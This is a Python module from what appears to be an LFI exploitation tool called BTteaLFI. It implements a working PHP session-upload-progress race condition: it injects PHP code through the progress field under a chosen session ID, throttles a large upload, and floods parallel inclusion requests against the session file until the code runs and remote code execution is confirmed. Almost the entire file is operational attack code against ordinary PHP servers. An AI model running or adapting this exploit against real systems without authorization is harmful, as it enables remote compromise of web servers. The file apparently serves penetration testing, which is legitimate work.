# BTteaLFI
# Copyright (C) 2024-2025 BTtea
#
# This file is licensed under GPLv2. See LICENSE.txt for details.

import re
import socket
import threading
import time
from lib.techniques.base import BaseTechnique, Finding
from lib.target import ParsedURL
from lib.http_client import SSL_CONTEXT
from lib.logger import random_string


class SessionUploadTechnique(BaseTechnique):
    """Session Upload Progress LFI race condition.

    PHP 5.4+ writes upload progress to the session file when
    ``session.upload_progress.enabled`` is On (the default).  By
    injecting PHP code via the progress-name form field and racing
    to include the session file via LFI before cleanup removes the
    data, we achieve remote code execution.

    Unlike the phpinfo race, this technique does NOT require a
    phpinfo page — it works on any default PHP 5.4+ environment.
    When ``--phpinfo`` is set, session settings are read from it;
    otherwise PHP defaults are assumed.
    """

    technique_id = 'SUP'
    technique_name = 'session upload progress'

    SESSION_DIRS_LINUX = [
        '/tmp',
        '/var/lib/php/sessions',
        '/var/lib/php/session',
    ]

    SESSION_DIRS_WINDOWS = [
        'C:/xampp/tmp',
        'C:/Windows/Temp',
    ]

    MAX_ATTEMPTS = 400
    LFI_THREADS = 15
    UPLOAD_SIZE = 200000
    CHUNK_SIZE = 512
    CHUNK_DELAY = 0.005
    RTT_THRESHOLD = 0.010  # 10ms — below this is "fast network"

    def _get_session_dirs(self):
        os_type = self.config.os_type
        if os_type == 'windows':
            return self.SESSION_DIRS_WINDOWS
        if os_type == 'linux':
            return self.SESSION_DIRS_LINUX
        return self.SESSION_DIRS_LINUX + self.SESSION_DIRS_WINDOWS

    def test(self, parts, injection_index, http_method,
             param_label=None):
        param_name = param_label or f'#{injection_index + 1}*'

        if not getattr(self.config, '_race_count_warned', False):
            self.config._race_count_warned = True
            self.logger.warning(
                "Under normal network conditions, the default "
                f"{self.config.race_count} attempts is usually sufficient. "
                "Use '--rc-count' to adjust the race condition attempt limit.")

        if self.config.backend_app not in ('php', 'all'):
            return None

        if self.config.suffix_ext:
            self.logger.debug(
                "skipping SUP: session files have no extension, "
                f"include() appends '{self.config.suffix_ext}'")
            return None

        msg = "testing session upload progress LFI"
        if self._should_skip(msg):
            return None
        self.logger.info(msg)

        # Read settings from phpinfo if available
        session_path = None
        cleanup_on = True
        progress_name = 'PHP_SESSION_UPLOAD_PROGRESS'

        if self.config.phpinfo:
            session_path, cleanup_on, progress_name = (
                self._read_phpinfo_settings())

        # Build list of session directories to try
        if session_path:
            session_dirs = [session_path]
        else:
            session_dirs = self._get_session_dirs()

        for s_dir in session_dirs:
            dir_msg = f"trying session directory: {s_dir}"
            if self._should_skip(dir_msg):
                continue
            self.logger.info(dir_msg)

            result = self._test_session(
                parts, injection_index, http_method,
                param_name, s_dir, cleanup_on, progress_name)
            if result == 'Q':
                return 'Q'
            if result == 'READ_ONLY':
                return None
            if isinstance(result, Finding):
                return result

        return None

    def _read_phpinfo_settings(self):
        """Read session settings from phpinfo if available."""
        resp = self._fetch_phpinfo()
        if not resp:
            return None, True, 'PHP_SESSION_UPLOAD_PROGRESS'

        enabled = self._extract_phpinfo_value(
            resp, 'session.upload_progress.enabled')
        if enabled and enabled.lower() in ('off', '0', ''):
            self.logger.info(
                "session.upload_progress.enabled is Off "
                "(from phpinfo), skipping")
            return None, True, 'PHP_SESSION_UPLOAD_PROGRESS'

        session_path = self._extract_phpinfo_value(
            resp, 'session.save_path')

        cleanup = self._extract_phpinfo_value(
            resp, 'session.upload_progress.cleanup')
        cleanup_on = not (cleanup and cleanup.lower() in
                          ('off', '0'))

        progress_name = self._extract_phpinfo_value(
            resp, 'session.upload_progress.name')
        if not progress_name:
            progress_name = 'PHP_SESSION_UPLOAD_PROGRESS'

        self.logger.debug(
            f"session settings (from phpinfo): "
            f"save_path={session_path}, "
            f"cleanup={'On' if cleanup_on else 'Off'}, "
            f"name={progress_name}")

        return session_path, cleanup_on, progress_name

    def _test_session(self, parts, idx, http_method,
                      param_name, session_save_path,
                      cleanup_on, progress_name):
        marker = random_string()
        php_code = f'<?php echo "{marker}"; ?>'

        session_id = 'bttealfi' + random_string()
        session_save_path = session_save_path.replace('\\', '/')
        if self.config.found_absolute:
            session_file = f'{session_save_path}/sess_{session_id}'
        elif self.config.found_move:
            traversal = '../' * self.config.found_move
            rel_path = re.sub(r'^[A-Za-z]:[\\/]', '', session_save_path).lstrip('/')
            session_file = f'{traversal}{rel_path}/sess_{session_id}'
        else:
            session_file = f'{session_save_path}/sess_{session_id}'

        extra = {
            'session_save_path': session_save_path,
            'progress_name': progress_name,
            'cleanup_on': cleanup_on,
        }

        self.logger.debug(f"session file target: {session_file}")

        target = self.config.target.parsed_url
        rtt = self._measure_rtt(target)
        fast_network = rtt is not None and rtt < self.RTT_THRESHOLD
        if rtt is not None:
            self.logger.debug(
                f"network RTT: {rtt*1000:.1f}ms "
                f"({'fast — using adaptive mode' if fast_network else 'normal mode'})")

        if not cleanup_on:
            self.logger.info(
                "session.upload_progress.cleanup is Off — "
                "no race needed, session data persists")
            return self._session_no_race(
                session_id, session_file, progress_name,
                php_code, parts, idx, http_method, param_name,
                marker, extra)

        boundary = f'BTteaLFI{random_string()}'
        upload_body = self._build_session_upload(
            boundary, php_code, progress_name)
        upload_body_bytes = upload_body.encode()

        uri = target.uri
        query = target.query.replace('*', '') if target.query else ''
        if query:
            uri += '?' + query

        cookie_line = f'PHPSESSID={session_id}'
        if self.config.target.cookie:
            cookie_line = (
                f'{self.config.target.cookie}; {cookie_line}')

        upload_headers = (
            f"POST {uri} HTTP/1.1\r\n"
            f"Host: {target.netloc}\r\n"
            f"Cookie: {cookie_line}\r\n"
            f"Content-Type: multipart/form-data; "
            f"boundary={boundary}\r\n"
            f"Content-Length: {len(upload_body_bytes)}\r\n"
            f"Connection: close\r\n"
            f"\r\n"
        )

        max_attempts = self.config.race_count
        read_only_flag = threading.Event()

        for attempt in range(1, max_attempts + 1):
            if attempt % 50 == 0:
                self.logger.debug(
                    f"session race: "
                    f"{attempt}/{max_attempts} attempts...")

            result = self._session_race_attempt(
                target, upload_headers.encode(),
                upload_body_bytes, session_file, parts, idx,
                http_method, param_name, marker, extra,
                read_only_flag=read_only_flag,
                fast_network=fast_network)
            if result == 'Q':
                return 'Q'
            if isinstance(result, Finding):
                self.logger.info(
                    f"{http_method} parameter '{param_name}' is "
                    f"vulnerable to session upload progress race "
                    f"condition — remote code execution achieved "
                    f"via session file inclusion! "
                    f"(won on attempt {attempt})", bold=True)
                return result
            if read_only_flag.is_set():
                self.logger.info(
                    f"session upload progress: target reads file "
                    f"content but does not execute PHP code "
                    f"(file_get_contents, not include)")
                return 'READ_ONLY'

        self.logger.info(
            f"session upload progress: failed to win the race "
            f"in {max_attempts} attempts "
            f"(save_path: {session_save_path})")
        return None

    def _session_no_race(self, session_id, session_file,
                         progress_name, php_code, parts, idx,
                         http_method, param_name, marker,
                         extra=None):
        """When cleanup is Off, just send the upload and include."""
        cfg = self.config
        target = cfg.target.parsed_url
        boundary = f'BTteaLFI{random_string()}'
        body = self._build_session_upload(
            boundary, php_code, progress_name)
        body_bytes = body.encode()

        uri = target.uri
        query = target.query.replace('*', '') if target.query else ''
        if query:
            uri += '?' + query

        cookie_line = f'PHPSESSID={session_id}'
        if cfg.target.cookie:
            cookie_line = f'{cfg.target.cookie}; {cookie_line}'

        req = (
            f"POST {uri} HTTP/1.1\r\n"
            f"Host: {target.netloc}\r\n"
            f"Cookie: {cookie_line}\r\n"
            f"Content-Type: multipart/form-data; "
            f"boundary={boundary}\r\n"
            f"Content-Length: {len(body_bytes)}\r\n"
            f"Connection: close\r\n"
            f"\r\n"
        )

        try:
            conn = socket.create_connection(
                (target.domain, target.port),
                timeout=cfg.timeout)
            if target.protocol == 'https':
                conn = SSL_CONTEXT.wrap_socket(
                    conn, server_hostname=target.domain)
            try:
                conn.sendall(req.encode() + body_bytes)
                while conn.recv(4096):
                    pass
            finally:
                conn.close()
        except (OSError, socket.timeout):
            return None

        resp, _ = self._inject_payload(
            session_file, idx, parts, http_method)
        if resp == 'Q':
            return 'Q'
        if resp and resp != '' and marker in resp.body:
            php_tag = f'<?php echo "{marker}"; ?>'
            if php_tag in resp.body:
                self.logger.info(
                    f"{http_method} parameter '{param_name}' — "
                    f"session data is readable but NOT executed "
                    f"(file_get_contents, not include)")
                return 'READ_ONLY'
            self.logger.info(
                f"{http_method} parameter '{param_name}' is "
                f"vulnerable to session upload progress "
                f"(no cleanup) — session data persists, "
                f"RCE achieved!", bold=True)
            return Finding(
                http_method=http_method,
                param_name=param_name,
                technique_type='session upload progress (no cleanup)',
                payload=session_file,
                move=0,
                extra=extra,
            )
        return None

    def _session_race_attempt(self, target, header_bytes,
                               body_bytes, session_file, parts,
                               idx, http_method, param_name,
                               marker, extra=None,
                               read_only_flag=None,
                               fast_network=False):
        upload_started = threading.Event()
        upload_done = threading.Event()

        chunk_delay = 0.02

        def upload_worker():
            try:
                conn = socket.create_connection(
                    (target.domain, target.port),
                    timeout=self.config.timeout + 10)
                conn.setsockopt(socket.IPPROTO_TCP,
                                socket.TCP_NODELAY, 1)
                try:
                    conn.setsockopt(socket.SOL_SOCKET,
                                    socket.SO_SNDBUF, 1024)
                except OSError:
                    pass
                if target.protocol == 'https':
                    conn = SSL_CONTEXT.wrap_socket(
                        conn, server_hostname=target.domain)
                try:
                    conn.sendall(header_bytes)
                    upload_started.set()
                    for i in range(0, len(body_bytes),
                                   self.CHUNK_SIZE):
                        end = i + self.CHUNK_SIZE
                        conn.sendall(body_bytes[i:end])
                        time.sleep(chunk_delay)
                    while True:
                        chunk = conn.recv(4096)
                        if not chunk:
                            break
                finally:
                    conn.close()
            except (OSError, socket.timeout):
                upload_started.set()
            finally:
                upload_done.set()

        t = threading.Thread(target=upload_worker, daemon=True)
        t.start()
        upload_started.wait(timeout=3)

        time.sleep(0.3)

        try:
            result = self._parallel_lfi(
                session_file, parts, idx, http_method,
                param_name, marker, extra=extra,
                read_only_flag=read_only_flag,
                stop_event=upload_done,
                loop=True)
        except KeyboardInterrupt:
            result = 'Q'

        upload_done.wait(timeout=5)
        return result

    def _parallel_lfi(self, payload, parts, idx, http_method,
                      param_name, marker, extra=None,
                      read_only_flag=None, stop_event=None,
                      loop=False):
        found = threading.Event()
        result_holder = [None]
        quit_flag = threading.Event()

        def lfi_worker():
            while True:
                if found.is_set() or quit_flag.is_set():
                    return
                try:
                    resp, _ = self._inject_payload(
                        payload, idx, parts, http_method)
                    if resp == 'Q':
                        quit_flag.set()
                        return
                    if resp and resp != '' and marker in resp.body:
                        php_tag = f'<?php echo "{marker}"; ?>'
                        if php_tag in resp.body:
                            if read_only_flag is not None:
                                read_only_flag.set()
                            return
                        result_holder[0] = Finding(
                            http_method=http_method,
                            param_name=param_name,
                            technique_type='session upload progress race',
                            payload=payload,
                            move=0,
                            extra=extra,
                        )
                        found.set()
                        return
                except Exception:
                    pass
                if not loop:
                    return
                if stop_event and stop_event.is_set():
                    return

        threads = []
        for _ in range(self.LFI_THREADS):
            t = threading.Thread(target=lfi_worker, daemon=True)
            t.start()
            threads.append(t)
        for t in threads:
            t.join(timeout=self.config.timeout + 5)

        if quit_flag.is_set():
            return 'Q'
        if found.is_set():
            return result_holder[0]
        return None

    # ------------------------------------------------------------------
    # Helpers
    # ------------------------------------------------------------------

    def _measure_rtt(self, target):
        """Measure TCP round-trip time to the target."""
        try:
            start = time.monotonic()
            conn = socket.create_connection(
                (target.domain, target.port), timeout=5)
            rtt = time.monotonic() - start
            conn.close()
            return rtt
        except (OSError, socket.timeout):
            return None

    def _build_session_upload(self, boundary, php_code,
                              progress_name):
        large_data = 'B' * self.UPLOAD_SIZE
        parts = []
        parts.append(
            f'--{boundary}\r\n'
            f'Content-Disposition: form-data; '
            f'name="{progress_name}"\r\n'
            f'\r\n'
            f'{php_code}\r\n'
        )
        parts.append(
            f'--{boundary}\r\n'
            f'Content-Disposition: form-data; name="file"; '
            f'filename="upload.bin"\r\n'
            f'Content-Type: application/octet-stream\r\n'
            f'\r\n'
            f'{large_data}\r\n'
        )
        parts.append(f'--{boundary}--\r\n')
        return ''.join(parts)

    def _fetch_phpinfo(self):
        parsed = ParsedURL(self.config.phpinfo)
        raw = self.config.phpinfo_req

        if raw:
            method = raw['method']
            uri = parsed.uri
            if parsed.query:
                uri += '?' + parsed.query
            hdrs = f"{method} {uri} HTTP/1.1\r\n"
            hdrs += f"Host: {parsed.netloc}\r\n"
            if raw.get('cookie'):
                hdrs += f"Cookie: {raw['cookie']}\r\n"
            for k, v in raw.get('headers', {}).items():
                hdrs += f"{k}: {v}\r\n"
            body = raw.get('data', '')
            if body:
                hdrs += f"Content-Length: {len(body.encode())}\r\n"
                if 'Content-Type' not in raw.get('headers', {}):
                    hdrs += ("Content-Type: application/x-www-form-"
                             "urlencoded\r\n")
            hdrs += "Connection: close\r\n\r\n"
            req = hdrs + body
        else:
            uri = parsed.uri
            if parsed.query:
                uri += '?' + parsed.query
            req = (
                f"GET {uri} HTTP/1.1\r\n"
                f"Host: {parsed.netloc}\r\n"
                f"Connection: close\r\n"
                f"\r\n"
            )
        try:
            conn = socket.create_connection(
                (parsed.domain, parsed.port),
                timeout=self.config.timeout)
            if parsed.protocol == 'https':
                conn = SSL_CONTEXT.wrap_socket(
                    conn, server_hostname=parsed.domain)
            try:
                conn.sendall(req.encode())
                data = b''
                while True:
                    chunk = conn.recv(8192)
                    if not chunk:
                        break
                    data += chunk
            finally:
                conn.close()

            text = data.decode(errors='replace')
            if ('phpinfo()' in text or 'PHP Version' in text
                    or 'PHP License' in text):
                return text
            return None
        except (OSError, socket.timeout):
            return None

    def _extract_phpinfo_value(self, phpinfo_text, directive):
        escaped = re.escape(directive)
        match = re.search(
            escaped + r'\s*</td>\s*<td[^>]*>([^<]*)</td>',
            phpinfo_text)
        if match:
            val = match.group(1).strip()
            if val and val not in ('no value', ''):
                return val
        match = re.search(
            escaped + r'\s+=>\s+(\S+)', phpinfo_text)
        if match:
            val = match.group(1).strip()
            if val and val not in ('no', 'no value'):
                return val
        return None
